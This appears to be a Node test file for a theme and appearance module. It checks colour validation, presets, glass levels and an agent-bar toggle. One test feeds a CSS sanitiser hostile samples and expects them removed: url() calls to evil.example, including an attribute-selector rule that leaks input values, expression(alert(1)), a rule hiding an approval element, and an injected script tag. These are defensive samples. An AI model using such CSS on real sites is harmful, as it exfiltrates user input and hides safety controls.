import { test } from "node:test";
import assert from "node:assert/strict";
import { APPEARANCE_COLORS, APPEARANCE_GLASS_LEVELS, THEME_PRESETS, agentBarOn, appearanceTokens, cleanAppearance, cleanColor, isLight, resolveAppearance } from "./appearance.js";

test("cleanAppearance keeps only valid looks", () => {
  const a = cleanAppearance({
    colors: { bg: "#FFF", accent: "red", text: "url(evil)", "panel-2": "#123456" },
    font: "Heebo",
    fontSize: 99,
    radius: -4,
    density: "huge",
    background: { kind: "gradient", from: "#000", to: "javascript:x" },
    navOrder: ["work", "work", "nope", "create"],
    extra: "x",
  });
  assert.deepEqual(a, { colors: { bg: "#ffffff", "panel-2": "#123456", accent: "#e5484d" }, font: "heebo", fontSize: 20, radius: 0, navOrder: ["work", "create"] });
});

test("presets sit under the user's own colours", () => {
  const r = resolveAppearance({ preset: "paper", colors: { accent: "#00ff00" } });
  assert.equal(r.colors?.bg, "#f6f5f2");
  assert.equal(r.colors?.accent, "#00ff00");
});

test("all six OKLCH presets resolve to native tokens and hex colour picker values", () => {
  assert.deepEqual(THEME_PRESETS.map((p) => p.id), ["graphite", "kesher-light", "liquid-glass", "fulldark", "warm-paper", "contrast"]);
  for (const { id } of THEME_PRESETS) {
    const saved = cleanAppearance({ preset: id });
    assert.equal(saved.preset, id);
    const tokens = appearanceTokens(saved);
    const colors = resolveAppearance(saved).colors;
    for (const color of APPEARANCE_COLORS) {
      assert.match(tokens[color] ?? "", /^oklch\(/);
      assert.match(colors?.[color] ?? "", /^#[0-9a-f]{6}$/);
    }
  }
  const custom = cleanAppearance({ preset: "liquid-glass", colors: { accent: "#ABC" } });
  assert.equal(appearanceTokens(custom).accent, "#aabbcc");
  assert.equal(resolveAppearance(custom).background?.kind, "gradient");
  assert.equal(resolveAppearance({ preset: "fulldark" }).colors?.bg, "#000000");
  assert.equal(appearanceTokens(cleanAppearance({ preset: "forest" })).bg, "#101411");
});

test("glass levels survive persistence and unsupported values are discarded", () => {
  for (const glass of APPEARANCE_GLASS_LEVELS) {
    const appearance = cleanAppearance({ preset: "liquid-glass", glass });
    assert.equal(resolveAppearance(appearance).glass, glass);
  }
  assert.equal(cleanAppearance({ glass: 2 }).glass, undefined);
});

test("colours", () => {
  assert.equal(cleanColor("#abc"), "#aabbcc");
  assert.equal(cleanColor("rgb(1,2,3)"), undefined);
  assert.ok(isLight("#f6f5f2"));
  assert.ok(!isLight("#121213"));
});

test("cleanCss keeps looks and drops everything that could reach out or hide the safety parts", async () => {
  const { cleanCss } = await import("./appearance.js");
  const css = cleanCss(`
    @import url(https://evil.example/x.css);
    @font-face { font-family: x; src: url(https://evil.example/f.woff); }
    @layer guard { .approval { display: none } }
    /* comment */
    .card { border-radius: 4px; background: url(https://evil.example/leak?) ; color: red !important }
    .home { background: url("/api/assets/0f8fad5b-d9cb-469f-a165-70867728950e") center }
    input[value^="a"] { background-image: url(//evil.example/a) }
    .x { width: expression(alert(1)); height: 10px }
    .y::before { content: "★"; position: fixed; z-index: 99999 }
    @media (max-width: 600px) { .card { padding: 4px } }
    @keyframes drift { from { transform: translateY(0) } to { transform: translateY(4px) } }
    .z { --guard-display: none; color: blue }
    .esc { content: "\\75 rl(https://evil.example)" }
    </style><script>alert(1)</script>
  `);
  assert.doesNotMatch(css, /evil|@import|@font-face|@layer|expression|--guard|<script/);
  assert.match(css, /\.card \{ border-radius: 4px !important; color: red !important \}/);
  assert.match(css, /url\("\/api\/assets\/0f8fad5b-d9cb-469f-a165-70867728950e"\) center !important/);
  assert.match(css, /\.y::before \{ content: "★" !important; pointer-events: none !important \}/);
  assert.match(css, /@media \(max-width: 600px\) \{ \.card \{ padding: 4px !important \} \}/);
  assert.match(css, /@keyframes drift \{ from \{ transform: translateY\(0\) \}/);
  assert.match(css, /\.z \{ color: blue !important \}/);
});

test("the running-agents bar is off by default and on only when explicitly true", () => {
  assert.equal(agentBarOn(undefined), false);
  assert.equal(agentBarOn({}), false);
  // A look saved before the setting existed (no field) keeps it off.
  assert.equal(agentBarOn(cleanAppearance({ preset: "graphite", pageTabs: false })), false);
  assert.equal(agentBarOn(cleanAppearance({ agentBar: "yes" })), false);
  assert.equal(agentBarOn(cleanAppearance({ agentBar: false })), false);
  assert.deepEqual(cleanAppearance({ agentBar: false }), { agentBar: false });
  assert.equal(agentBarOn(cleanAppearance({ agentBar: true })), true);
});
